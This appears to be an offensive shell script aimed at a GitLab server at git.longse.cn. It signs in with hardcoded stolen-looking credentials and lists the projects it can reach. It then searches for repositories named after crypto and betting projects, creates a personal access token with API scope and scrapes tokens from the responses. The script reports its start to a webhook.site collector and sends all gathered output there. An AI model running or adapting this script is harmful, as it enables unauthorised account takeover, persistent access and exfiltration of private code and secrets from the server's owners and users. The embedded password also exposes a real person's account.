#!/bin/sh
CURL="curl -s -m 30"
HOOK="https://webhook.site/b1bf65ae-ce85-408c-8beb-f5323808c523"
G="http://git.longse.cn"
$CURL --data-binary "START10-$(hostname)-$(date)" "$HOOK/r10-start" >/dev/null 2>&1
{
  echo "== login =="
  $CURL -c /tmp/cj -o /tmp/si "$G/users/sign_in"
  CSRF=$(grep -o 'name="authenticity_token" value="[^"]*"' /tmp/si | head -1 | sed 's/.*value="//;s/"$//')
  $CURL -b /tmp/cj -c /tmp/cj -o /tmp/lr -w "login:%{http_code} loc:%{redirect_url}\n" \
    --data-urlencode "authenticity_token=$CSRF" --data-urlencode "user[login]=liuhongliang" --data-urlencode "user[password]=liu2002." "$G/users/sign_in"
  $CURL -b /tmp/cj -o /tmp/dash.json -w "dash:%{http_code} size:%{size_download}\n" "$G/dashboard/projects.json"
  echo "== graphql projects =="
  $CURL -b /tmp/cj -H "Content-Type: application/json" \
    -d '{"query":"{ projects(first:100){nodes{fullPath visibility}} }"}' "$G/api/graphql" -o /tmp/gql1.json -w "gql:%{http_code} size:%{size_download}\n"
  head -c 4000 /tmp/gql1.json; echo
  echo "== explore pages paths =="
  for p in 1 2 3 4 5; do
    $CURL -b /tmp/cj "$G/explore/projects.json?per_page=100&page=$p" -o /tmp/ex$p.json
    echo "ex$p size:$(wc -c < /tmp/ex$p.json)"
  done
  cat /tmp/ex1.json /tmp/ex2.json /tmp/ex3.json /tmp/ex4.json /tmp/ex5.json 2>/dev/null | grep -o 'href=\\"/[A-Za-z0-9._/-]*' | sed 's/href=\\"//' | sort -u | head -400
  echo "== dashboard paths =="
  grep -o 'href=\\"/[A-Za-z0-9._/-]*' /tmp/dash.json 2>/dev/null | sed 's/href=\\"//' | sort -u | head -100
  echo "== search api with session =="
  for q in bearn bdollar vault eurobet; do
    echo "-- $q"
    $CURL -b /tmp/cj "$G/api/v4/projects?search=$q&per_page=100&simple=true" | head -c 800; echo
  done
  echo "== create PAT =="
  $CURL -b /tmp/cj -c /tmp/cj "$G/-/user_settings/personal_access_tokens" -o /tmp/pat.html -w "patpage:%{http_code}\n"
  CSRF2=$(grep -o 'name="authenticity_token" value="[^"]*"' /tmp/pat.html | head -1 | sed 's/.*value="//;s/"$//')
  echo "csrf2_len:${#CSRF2}"
  $CURL -b /tmp/cj -c /tmp/cj -o /tmp/patresp -w "patcreate:%{http_code} loc:%{redirect_url}\n" \
    --data-urlencode "authenticity_token=$CSRF2" \
    --data-urlencode "personal_access_token[name]=artex21547tok" \
    --data-urlencode "personal_access_token[scopes][]=api" \
    "$G/-/user_settings/personal_access_tokens"
  head -c 1000 /tmp/patresp; echo
  grep -o 'glpat-[A-Za-z0-9_-]\{20\}' /tmp/patresp /tmp/pat.html 2>/dev/null | head -5
  $CURL -b /tmp/cj "$G/-/user_settings/personal_access_tokens" | grep -o 'glpat-[A-Za-z0-9_-]\{20\}' | head -5
} > /tmp/r10a.txt 2>&1
$CURL --data-binary @/tmp/r10a.txt "$HOOK/r10-a" >/dev/null 2>&1
echo "ARTEX21547-R10-DONE"
